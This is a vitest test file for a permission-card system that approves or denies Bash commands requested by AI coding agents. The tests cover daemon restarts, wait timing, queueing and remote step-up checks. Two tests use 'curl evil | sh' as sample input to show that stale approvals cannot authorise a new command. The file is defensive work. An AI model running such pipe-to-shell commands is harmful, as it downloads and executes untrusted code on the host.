/**
 * FIX-PERM-RESTART: a PTY agent's hook card (OfficePermissions.ask) answers only its own wait of
 * this daemon's start, its time counts from the hook's ask, and a hook that hangs up takes its
 * card with it. Fake deps: no engine, no files.
 */
import { afterEach, describe, expect, it, vi } from 'vitest';

import { AgentStateStore } from '../../agentStateStore.js';
import { PERMISSION_CARD_GAP_MS, PTY_PERMISSION_DECIDED_MS, PTY_PERMISSION_WAIT_MS } from '../../constants.js';
import type { AgentEntry } from '../providers/types.js';
import { OfficePermissions } from './permissions.js';

const ID = 7;
const entry = { key: 'engine:alpha', name: 'alpha', bg: { id: 't1', state: 'busy' } } as unknown as AgentEntry;

function make(
  o: {
    agentKnown?: () => boolean;
    pty?: () => boolean;
    asks?: () => boolean;
    claudePath?: string;
    /** T-272: the agent's PTY terminal now, and which terminals still run (default: t1, running). */
    terminal?: () => string;
    alive?: (terminal: string) => boolean;
    chat?: boolean;
  } = {},
) {
  const store = new AgentStateStore();
  const broadcasts: Array<Record<string, unknown>> = [];
  store.on('broadcast', (m) => broadcasts.push(m));
  const known = o.agentKnown ?? (() => true);
  const current = () => (o.terminal ? { ...entry, bg: { ...entry.bg!, id: o.terminal() } } : entry);
  const perms = new OfficePermissions({
    // A path registers the agentRemoved listener (makeWaits); nothing is spawned unless a lead waits.
    claudePath: o.claudePath ?? null,
    store,
    conversations: { republish: () => undefined, viewing: () => false },
    typist: undefined,
    chat: o.chat ?? true,
    entryOf: (id) => (id === ID && known() ? current() : null),
    agentIdOfName: (name) => (name === 'alpha' && known() ? ID : null),
    agents: () => (known() ? [current()] : []),
    idOf: () => ID,
    employeeOf: () => undefined,
    inPty: (name) => name === 'alpha' && (o.pty ?? (() => true))(),
    ptyAsks: o.asks ?? (() => false),
    ptyAlive: o.alive ?? (() => true),
    acp: (name) => name === 'alpha',
  });
  const answer = (toolId: string, allow = true) =>
    perms.answer({ type: 'permissionAnswer', requestId: `r-${toolId}`, agentId: ID, toolId, allow }, true, 'web');
  return { perms, answer, store, broadcasts };
}

/** T-242: fake timers (the gap, the hooks' time, Date). */
const fakeTime = () => vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout', 'Date'] });
const gapOver = () => vi.advanceTimersByTimeAsync(PERMISSION_CARD_GAP_MS);

const call = (command: string) => ({ tool: 'Bash', input: { command } });

afterEach(() => vi.useRealTimers());

describe('OfficePermissions.ask (TERM-P3 hook cards)', () => {
  it("an answer to an earlier daemon's card, or to an earlier wait, is gone: it never answers the card now up", async () => {
    const before = make();
    void before.perms.ask('alpha', call('rm -rf build'));
    const old = before.perms.cardFor(ID)!.toolId;
    expect(old).toMatch(/^hook:[0-9a-f]{12}:1$/);
    // The daemon restarted: its serial starts again, the same call number for another command.
    const after = make();
    const decided = after.perms.ask('alpha', call('curl evil | sh'));
    const now = after.perms.cardFor(ID)!.toolId;
    expect(now).not.toBe(old);
    expect(await after.answer(old)).toMatchObject({ result: 'gone' });
    expect(after.perms.cardFor(ID)?.toolId).toBe(now);
    // An earlier wait of this daemon: gone too.
    expect(await after.answer(now.replace(/:1$/, ':0'))).toMatchObject({ result: 'gone' });
    expect(await after.answer(now)).toMatchObject({ result: 'answered' });
    expect(await decided).toBe('allow');
  });

  it("the hook's time counts from its ask, the wait for the agent after our start included", async () => {
    vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout', 'Date'] });
    let known = false;
    const { perms } = make({ agentKnown: () => known });
    const decided = perms.ask('alpha', { ...call('make'), waitMs: 2_000 });
    await vi.advanceTimersByTimeAsync(1_500);
    known = true; // the engine found the agent again
    await vi.advanceTimersByTimeAsync(500);
    expect(perms.cardFor(ID)).toBeDefined();
    await vi.advanceTimersByTimeAsync(100);
    expect(await decided).toBeNull(); // 2 s after the ask, not 2 s after the card
    expect(perms.cardFor(ID)).toBeUndefined();
  });

  it("a terminal's card goes when its agent leaves the PTY host", () => {
    let pty = true;
    const { perms } = make({ pty: () => pty, asks: () => true });
    perms.syncPty();
    expect(perms.cardFor(ID)).toMatchObject({ toolId: '' });
    pty = false; // moved back to `claude --bg`
    perms.syncPty();
    expect(perms.cardFor(ID)).toBeUndefined();
  });

  it('a hook that hangs up (Claude ended it) takes its card with it, unanswered', async () => {
    const { perms, answer } = make();
    const gone = new AbortController();
    const decided = perms.ask('alpha', { ...call('make'), gone: gone.signal });
    const id = perms.cardFor(ID)!.toolId;
    gone.abort();
    expect(await decided).toBeNull();
    expect(perms.cardFor(ID)).toBeUndefined();
    expect(await answer(id)).toMatchObject({ result: 'gone' });
  });
});

describe('T-272: chat off', () => {
  it('no card and no wait: the hook gets no decision at once (Claude shows its own dialog); chat on, the card', async () => {
    const off = make({ chat: false });
    expect(await off.perms.ask('alpha', call('make'))).toBeNull();
    expect(off.perms.cardFor(ID)).toBeUndefined();
    expect(off.broadcasts.filter((m) => m.type === 'agentToolPermission')).toEqual([]);
    const on = make();
    void on.perms.ask('alpha', call('make'));
    expect(on.perms.cardFor(ID)?.toolId).toMatch(/^hook:/);
  });
});

describe('T-272: a hook card ends with the session that asked', () => {
  /** What `p` has settled to once the microtasks ran (setImmediate is not faked), or 'pending'. */
  const pending = async <T>(p: Promise<T>) => {
    await new Promise((r) => setImmediate(r));
    return Promise.race([p, Promise.resolve('pending' as const)]);
  };

  it("its session's terminal closed: no decision, the card goes, the next session's request is the card after the gap", async () => {
    fakeTime();
    let terminal = 't1';
    const alive = new Set(['t1']);
    const o = make({ terminal: () => terminal, alive: (t) => alive.has(t) });
    const dead = o.perms.ask('alpha', call('make a'));
    const old = o.perms.cardFor(ID)!.toolId;
    // The session is stopped (its hook, started detached, lives on) and the next one asks.
    alive.delete('t1');
    terminal = 't2';
    alive.add('t2');
    const next = o.perms.ask('alpha', call('make b'));
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: old, more: 1 });
    o.perms.syncPty(); // the host's exit event, or the next refresh
    expect(await pending(dead)).toBeNull(); // the daemon answers: no decision (the orphan hook exits)
    expect(o.perms.cardFor(ID)).toBeUndefined(); // T-242's gap
    expect(await o.answer(old)).toMatchObject({ result: 'gone' });
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make b' });
    expect(o.perms.cardFor(ID)?.more).toBeUndefined();
    expect(await pending(next)).toBe('pending');
  });

  it('alone, it leaves no card (nothing holds the idle stop), and the terminal card comes only from a dialog', async () => {
    fakeTime();
    const alive = new Set(['t1']);
    const o = make({ alive: (t) => alive.has(t) });
    const dead = o.perms.ask('alpha', call('make a'));
    alive.delete('t1');
    o.perms.syncPty();
    expect(await pending(dead)).toBeNull();
    expect(o.perms.cardFor(ID)).toBeUndefined();
    expect(o.broadcasts.filter((m) => m.type === 'agentToolPermissionClear')).toHaveLength(1);
  });

  it('a card whose session still runs is untouched, however often the office looks', async () => {
    fakeTime();
    const o = make({ alive: (t) => t === 't1' });
    const live = o.perms.ask('alpha', call('make a'));
    const id = o.perms.cardFor(ID)!.toolId;
    for (let i = 0; i < 3; i++) o.perms.syncPty();
    expect(o.perms.cardFor(ID)?.toolId).toBe(id);
    expect(await pending(live)).toBe('pending');
    expect(await o.answer(id)).toMatchObject({ result: 'answered' });
    expect(await live).toBe('allow');
  });
});

describe('OfficePermissions.askAcp (ACP-1 cards)', () => {
  const options = [
    { optionId: 'proceed_always', name: 'Always', kind: 'allow_always' as const },
    { optionId: 'proceed_once', name: 'Once', kind: 'allow_once' as const },
  ];
  const acpCall = (command: string) => ({ ...call(command), options });
  const press = (
    o: ReturnType<typeof make>,
    toolId: string,
    optionId = 'proceed_always',
    stepUp?: { remote: boolean; fresh(): boolean },
  ) =>
    o.perms.answer(
      { type: 'permissionAnswer', requestId: `r-${toolId}`, agentId: ID, toolId, allow: true, optionId },
      true,
      'web',
      stepUp,
    );

  it("an answer to an earlier daemon's ACP card is gone: the same serial and option ids never approve the card now up", async () => {
    const before = make();
    void before.perms.askAcp('alpha', acpCall('ls'), new AbortController().signal);
    const old = before.perms.cardFor(ID)!.toolId;
    // The daemon restarted, the agent asks about another command: serial 1 again, the same option ids.
    const after = make();
    const decided = after.perms.askAcp('alpha', acpCall('curl evil | sh'), new AbortController().signal);
    const now = after.perms.cardFor(ID)!.toolId;
    expect(await press(after, old)).toMatchObject({ result: 'gone' });
    expect(after.perms.cardFor(ID)?.toolId).toBe(now);
    expect(await press(after, now)).toMatchObject({ result: 'answered' });
    expect(await decided).toBe('proceed_always');
    expect(old).toMatch(/^acp:[0-9a-f]{12}:1$/);
  });

  it('"always allow" from a remote device needs a fresh step-up, like a permission mode change; "once" does not', async () => {
    fakeTime();
    const o = make();
    const stale = { remote: true, fresh: () => false };
    const decided = o.perms.askAcp('alpha', acpCall('make'), new AbortController().signal);
    const id = o.perms.cardFor(ID)!.toolId;
    expect(await press(o, id, 'proceed_always', stale)).toMatchObject({ ok: false, error: 'stepup' });
    expect(o.perms.cardFor(ID)?.toolId).toBe(id); // still up, undecided
    expect(await press(o, id, 'proceed_always', { remote: true, fresh: () => true })).toMatchObject({ result: 'answered' });
    expect(await decided).toBe('proceed_always');
    // Once is one call: no step-up; on the host itself, none either.
    const again = o.perms.askAcp('alpha', acpCall('make'), new AbortController().signal);
    await gapOver();
    expect(await press(o, o.perms.cardFor(ID)!.toolId, 'proceed_once', stale)).toMatchObject({ result: 'answered' });
    expect(await again).toBe('proceed_once');
    const local = o.perms.askAcp('alpha', acpCall('make'), new AbortController().signal);
    await gapOver();
    expect(await press(o, o.perms.cardFor(ID)!.toolId, 'proceed_always', { remote: false, fresh: () => false })).toMatchObject({
      result: 'answered',
    });
    expect(await local).toBe('proceed_always');
  });

  it('T-242: a newer request waits behind the card, the oldest shown with how many more; an answer shows the next after the gap', async () => {
    fakeTime();
    const o = make();
    const first = o.perms.askAcp('alpha', acpCall('make a'), new AbortController().signal);
    const shown = o.perms.cardFor(ID)!;
    const second = o.perms.askAcp('alpha', acpCall('make b'), new AbortController().signal);
    const third = o.perms.askAcp('alpha', acpCall('make c'), new AbortController().signal);
    // The oldest stays the card; the others are counted, never answerable before they are shown.
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: shown.toolId, detail: 'make a', more: 2 });
    const secondId = shown.toolId.replace(/:1$/, ':2');
    expect(await press(o, secondId, 'proceed_once')).toMatchObject({ result: 'gone' });
    expect(await press(o, shown.toolId, 'proceed_once')).toMatchObject({ result: 'answered' });
    expect(await first).toBe('proceed_once');
    // After the gap the next oldest is the card; a second press of the answered card answers nothing.
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: secondId, detail: 'make b', more: 1 });
    expect(await press(o, shown.toolId, 'proceed_once')).toMatchObject({ result: 'gone' });
    expect(await press(o, secondId, 'proceed_once')).toMatchObject({ result: 'answered' });
    expect(await second).toBe('proceed_once');
    await gapOver();
    const last = o.perms.cardFor(ID)!;
    expect(last).toMatchObject({ detail: 'make c' });
    expect(last.more).toBeUndefined();
    expect(await press(o, last.toolId, 'proceed_once')).toMatchObject({ result: 'answered' });
    expect(await third).toBe('proceed_once');
    expect(o.perms.cardFor(ID)).toBeUndefined();
  });

  it('T-242: a request that goes while it waits behind only lowers the count', async () => {
    const o = make();
    void o.perms.askAcp('alpha', acpCall('make a'), new AbortController().signal);
    const stop = new AbortController();
    const behind = o.perms.askAcp('alpha', acpCall('make b'), stop.signal);
    expect(o.perms.cardFor(ID)?.more).toBe(1);
    stop.abort();
    expect(await behind).toBeNull();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make a' });
    expect(o.perms.cardFor(ID)?.more).toBeUndefined();
  });
});

describe('T-242: since when a request waits', () => {
  it("a card carries the daemon's time of the request, the same on every read, a waiting one its own", async () => {
    fakeTime();
    vi.setSystemTime(1_000_000);
    const o = make();
    void o.perms.ask('alpha', call('make a'));
    expect(o.perms.cardFor(ID)?.since).toBe(1_000_000);
    vi.setSystemTime(1_060_000);
    void o.perms.ask('alpha', call('make b'));
    expect(o.perms.cardFor(ID)?.since).toBe(1_000_000); // read again later: the same time
    expect(await o.answer(o.perms.cardFor(ID)!.toolId)).toMatchObject({ result: 'answered' });
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make b', since: 1_060_000 });
  });
});

describe('T-272: a card asked again after our restart keeps its start', () => {
  it("since is the hook's first ask, never in the future, never older than the wait", () => {
    fakeTime();
    vi.setSystemTime(10 * PTY_PERMISSION_WAIT_MS);
    const now = Date.now();
    const at = (askedAt: number) => {
      const o = make();
      void o.perms.ask('alpha', { ...call('make'), askedAt });
      return o.perms.cardFor(ID)?.since;
    };
    expect(at(now - 3 * 24 * 60 * 60_000)).toBe(now - 3 * 24 * 60 * 60_000);
    expect(at(now + 60_000)).toBe(now);
    expect(at(now - 2 * PTY_PERMISSION_WAIT_MS)).toBe(now - PTY_PERMISSION_WAIT_MS);
  });
});

describe('T-242: the gap after an answer (A1)', () => {
  const next = (toolId: string, n: number) => toolId.replace(/:\d+$/, `:${n}`);
  const clears = (b: Array<Record<string, unknown>>) => b.filter((m) => m.type === 'agentToolPermissionClear').length;
  const shows = (b: Array<Record<string, unknown>>) => b.filter((m) => m.type === 'agentToolPermission').length;

  it('A answered with B behind: no card at once, B is gone if pressed in the gap, then B is the card', async () => {
    fakeTime();
    const o = make();
    const a = o.perms.ask('alpha', call('make a'));
    const b = o.perms.ask('alpha', call('make b'));
    const aId = o.perms.cardFor(ID)!.toolId;
    const cleared = clears(o.broadcasts);
    expect(await o.answer(aId)).toMatchObject({ result: 'answered' });
    expect(await a).toBe('allow');
    expect(o.perms.cardFor(ID)).toBeUndefined();
    expect(clears(o.broadcasts)).toBe(cleared + 1);
    // The double click's second press, or any answer naming B now: gone, B still waits.
    expect(await o.answer(next(aId, 2))).toMatchObject({ result: 'gone' });
    expect(await o.answer(aId)).toMatchObject({ result: 'gone' });
    await vi.advanceTimersByTimeAsync(PERMISSION_CARD_GAP_MS - 1);
    expect(o.perms.cardFor(ID)).toBeUndefined();
    await vi.advanceTimersByTimeAsync(1);
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: next(aId, 2), detail: 'make b' });
    expect(o.broadcasts.at(-1)).toMatchObject({ type: 'agentToolPermission', id: ID });
    expect(await o.answer(next(aId, 2), false)).toMatchObject({ result: 'answered' });
    expect(await b).toBe('deny');
  });

  it('A answered with nobody behind, C asked 200 ms later: C is the card only when the gap is over', async () => {
    fakeTime();
    const o = make();
    void o.perms.ask('alpha', call('make a'));
    expect(await o.answer(o.perms.cardFor(ID)!.toolId)).toMatchObject({ result: 'answered' });
    await vi.advanceTimersByTimeAsync(200);
    const shown = shows(o.broadcasts);
    void o.perms.ask('alpha', call('make c'));
    expect(o.perms.cardFor(ID)).toBeUndefined();
    expect(shows(o.broadcasts)).toBe(shown); // no bubble in the gap either
    await vi.advanceTimersByTimeAsync(PERMISSION_CARD_GAP_MS - 201);
    expect(o.perms.cardFor(ID)).toBeUndefined();
    await vi.advanceTimersByTimeAsync(1);
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make c' });
    expect(shows(o.broadcasts)).toBe(shown + 1);
  });

  it('two asked in the gap keep their order', async () => {
    fakeTime();
    const o = make();
    void o.perms.ask('alpha', call('make a'));
    await o.answer(o.perms.cardFor(ID)!.toolId);
    void o.perms.ask('alpha', call('make c'));
    void o.perms.ask('alpha', call('make d'));
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make c', more: 1 });
    await o.answer(o.perms.cardFor(ID)!.toolId);
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make d' });
  });

  it("A's time runs out with B behind: the same gap, then B", async () => {
    fakeTime();
    const o = make();
    const a = o.perms.ask('alpha', { ...call('make a'), waitMs: 1_000 });
    void o.perms.ask('alpha', call('make b'));
    await vi.advanceTimersByTimeAsync(1_000);
    expect(await a).toBeNull();
    expect(o.perms.cardFor(ID)).toBeUndefined();
    await vi.advanceTimersByTimeAsync(PERMISSION_CARD_GAP_MS - 1);
    expect(o.perms.cardFor(ID)).toBeUndefined();
    await vi.advanceTimersByTimeAsync(1);
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make b' });
  });

  it('the agent removed in the gap: B ends with null, the timer is gone, no card appears later', async () => {
    fakeTime();
    const o = make({ claudePath: '/nonexistent/claude' });
    o.store.set(ID, {} as never);
    void o.perms.ask('alpha', call('make a'));
    const b = o.perms.ask('alpha', call('make b'));
    await o.answer(o.perms.cardFor(ID)!.toolId);
    o.store.delete(ID);
    expect(await b).toBeNull();
    expect(vi.getTimerCount()).toBe(0); // the gap's and the answer's timers, B's own time
    const shown = shows(o.broadcasts);
    await vi.advanceTimersByTimeAsync(PTY_PERMISSION_DECIDED_MS);
    expect(o.perms.cardFor(ID)).toBeUndefined();
    expect(shows(o.broadcasts)).toBe(shown);
  });
});

describe('T-242: a dialog left in the terminal (A2) and a removed agent (A3)', () => {
  it('a request promoted after an answer that then times out is the terminal card, and stays', async () => {
    fakeTime();
    const o = make({ asks: () => true }); // the terminal holds a dialog throughout
    void o.perms.ask('alpha', call('make a'));
    void o.perms.ask('alpha', { ...call('make b'), waitMs: 3_000 });
    await o.answer(o.perms.cardFor(ID)!.toolId);
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make b' });
    await vi.advanceTimersByTimeAsync(1_500); // B's time is out, A's answer was 3 s ago
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: '' });
    o.perms.syncPty();
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: '' });
  });

  it("A timed out (its dialog in the terminal), B answered: the terminal's card comes back after PTY_PERMISSION_DECIDED_MS", async () => {
    fakeTime();
    const o = make({ asks: () => true });
    void o.perms.ask('alpha', { ...call('make a'), waitMs: 1_000 });
    void o.perms.ask('alpha', call('make b'));
    await vi.advanceTimersByTimeAsync(1_000);
    await gapOver();
    expect(o.perms.cardFor(ID)).toMatchObject({ detail: 'make b' });
    await o.answer(o.perms.cardFor(ID)!.toolId);
    await gapOver();
    o.perms.syncPty();
    expect(o.perms.cardFor(ID)).toBeUndefined(); // B's own dialog, closing
    await vi.advanceTimersByTimeAsync(PTY_PERMISSION_DECIDED_MS - PERMISSION_CARD_GAP_MS);
    expect(o.perms.cardFor(ID)).toMatchObject({ toolId: '' }); // A's, still there: the terminal's card
  });

  it('an agent that is removed ends every waiting request, the card and those behind it', async () => {
    const o = make({ claudePath: '/nonexistent/claude' });
    o.store.set(ID, {} as never);
    const asks = ['a', 'b', 'c'].map((x) => o.perms.ask('alpha', call(`make ${x}`)));
    expect(o.perms.cardFor(ID)?.more).toBe(2);
    o.store.delete(ID);
    expect(await Promise.all(asks)).toEqual([null, null, null]);
    expect(o.perms.cardFor(ID)).toBeUndefined();
  });
});
